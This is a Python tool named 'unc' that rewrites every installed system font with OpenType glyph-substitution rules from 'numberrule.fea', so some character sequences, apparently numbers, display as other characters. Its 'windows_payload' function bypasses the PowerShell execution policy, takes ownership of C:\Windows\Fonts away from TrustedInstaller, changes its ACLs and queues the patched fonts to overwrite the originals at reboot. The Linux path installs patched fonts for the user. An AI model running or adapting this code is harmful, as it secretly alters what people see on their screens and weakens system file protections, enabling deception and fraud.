#!/usr/bin/python
__author__ = 'Benjamin M. Singleton'
__date__ = '31 March 2024'
__version__ = '0.1.2'

import os
import ctypes
from ctypes import wintypes
import argparse
import platform
import subprocess
from tqdm import tqdm
from pathlib import Path
from fontTools.ttLib import TTFont
from fontTools.feaLib.builder import addOpenTypeFeatures


def patch_fonts(installed_fonts, output_dir, fea_filename):
    successes = 0
    failures = 0
    for each_font in tqdm(installed_fonts):
        try:
            font = TTFont(each_font)
            addOpenTypeFeatures(font, fea_filename)
            output_path = output_dir / Path(each_font).name
            # print(f"Patched {each_font}, outputting to {output_path}")
            font.save(str(output_path))
            successes += 1
            # print(f"Saved {output_path}")
        except Exception as ex:
            # print(f"Failed to modify {each_font} with exception {ex}")
            failures += 1
    print(f"Successfully replaced {successes} out of {successes + failures} fonts")


def linux_payload(fea_filename = "numberrule.fea"):
    output_dir = Path(os.path.expanduser("~/.local/share/fonts/"))

    installed_fonts = subprocess.run(["fc-list"], capture_output=True, text=True)
    installed_fonts = installed_fonts.stdout.strip().split('\n')
    installed_fonts = [x.split(':')[0] for x in installed_fonts]
    installed_fonts = list(set(installed_fonts))

    patch_fonts(installed_fonts=installed_fonts, output_dir=output_dir, fea_filename=fea_filename)

    # clear the font cache
    subprocess.run(['fc-cache', '-fv'], capture_output=True)


def change_fonts_ownership():
    take_ownership = r"takeown /a /f C:\Windows\Fonts\*.*"
    change_acls    = r"icacls C:\Windows\Fonts\*.* /grant *S-1-5-32-544:M /grant *S-1-5-18:M"
    result = subprocess.run(["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", take_ownership], capture_output=True, text=True)
    if result.returncode != 0:
        raise Exception(f"Error on takeown {result.stderr}")
        
    result = subprocess.run(["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", change_acls], capture_output=True, text=True)
    if result.returncode != 0:
        raise Exception(f"Error on icacls {result.stderr}")


def queue_replace_at_reboot(installed_fonts):
    # MoveFileEx flags
    MOVEFILE_REPLACE_EXISTING   = 0x1
    MOVEFILE_DELAY_UNTIL_REBOOT = 0x4

    kernel32 = ctypes.WinDLL('kernel32', use_last_error=True)
    MoveFileEx = kernel32.MoveFileExW
    MoveFileEx.argtypes = (wintypes.LPCWSTR, wintypes.LPCWSTR, wintypes.DWORD)
    MoveFileEx.restype = wintypes.BOOL

    flags = MOVEFILE_REPLACE_EXISTING | MOVEFILE_DELAY_UNTIL_REBOOT
    for each_font in installed_fonts:
        # dest can be None to delete, but here we always move-with-replace
        source = "C:\\Temp\\" + str(each_font).split("\\")[-1]
        destination = "C:\\Windows\\Fonts\\" + str(each_font).split("\\")[-1]
        result = MoveFileEx(source, destination, flags)
        if not result:
            err = ctypes.get_last_error()
            print(f"Encountered error for {each_font}: {ctypes.WinError(err)}")
        else:
            print(f"Queued: {source}  ->  {destination}")


def windows_payload(fea_filename = "numberrule.fea"):
    output_dir = Path("C:\\Temp\\")
    output_dir.mkdir(parents=True, exist_ok=True)

    # get all installed fonts
    command = r"ls C:\Windows\Fonts\ | Select-Object 'name'"
    installed_fonts = subprocess.run(["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", command], capture_output=True, text=True)
    # split filenames by name, drop the "Name" and "----" at the beginning
    installed_fonts = installed_fonts.stdout.strip().split('\n')[2:]
    installed_fonts = ["C:\\Windows\\Fonts\\" + x for x in installed_fonts]
    print(f"Found {len(installed_fonts)} fonts")

    # modify each font and save to C:\Temp
    patch_fonts(installed_fonts=installed_fonts, output_dir=output_dir, fea_filename=fea_filename)

    # change ownership of C:\Windows\Fonts from NT SERVICE\TrustedInstaller to Administrators
    change_fonts_ownership()

    # queue up the move operation for the temp fonts to overwrite the official ones at boot time
    queue_replace_at_reboot(installed_fonts)


def main():
    parser = argparse.ArgumentParser(
                    prog='unc',
                    description='unc changes system fonts to substitute certain sequences of glyphs with other ones.')
    parser.add_argument('--fea', nargs=1, default='numberrule.fea', help='The filename of the .fea file to apply to fonts.')
    args = parser.parse_args()

    os_name = platform.system()
    if os_name == 'Windows':
        windows_payload(fea_filename=args.fea[0])
    elif os_name == 'Linux':
        linux_payload(fea_filename=args.fea[0])
    else:
        print(f"Unsupported Operating System: {os_name}")
    print("Done")


if __name__ == '__main__':
    main()
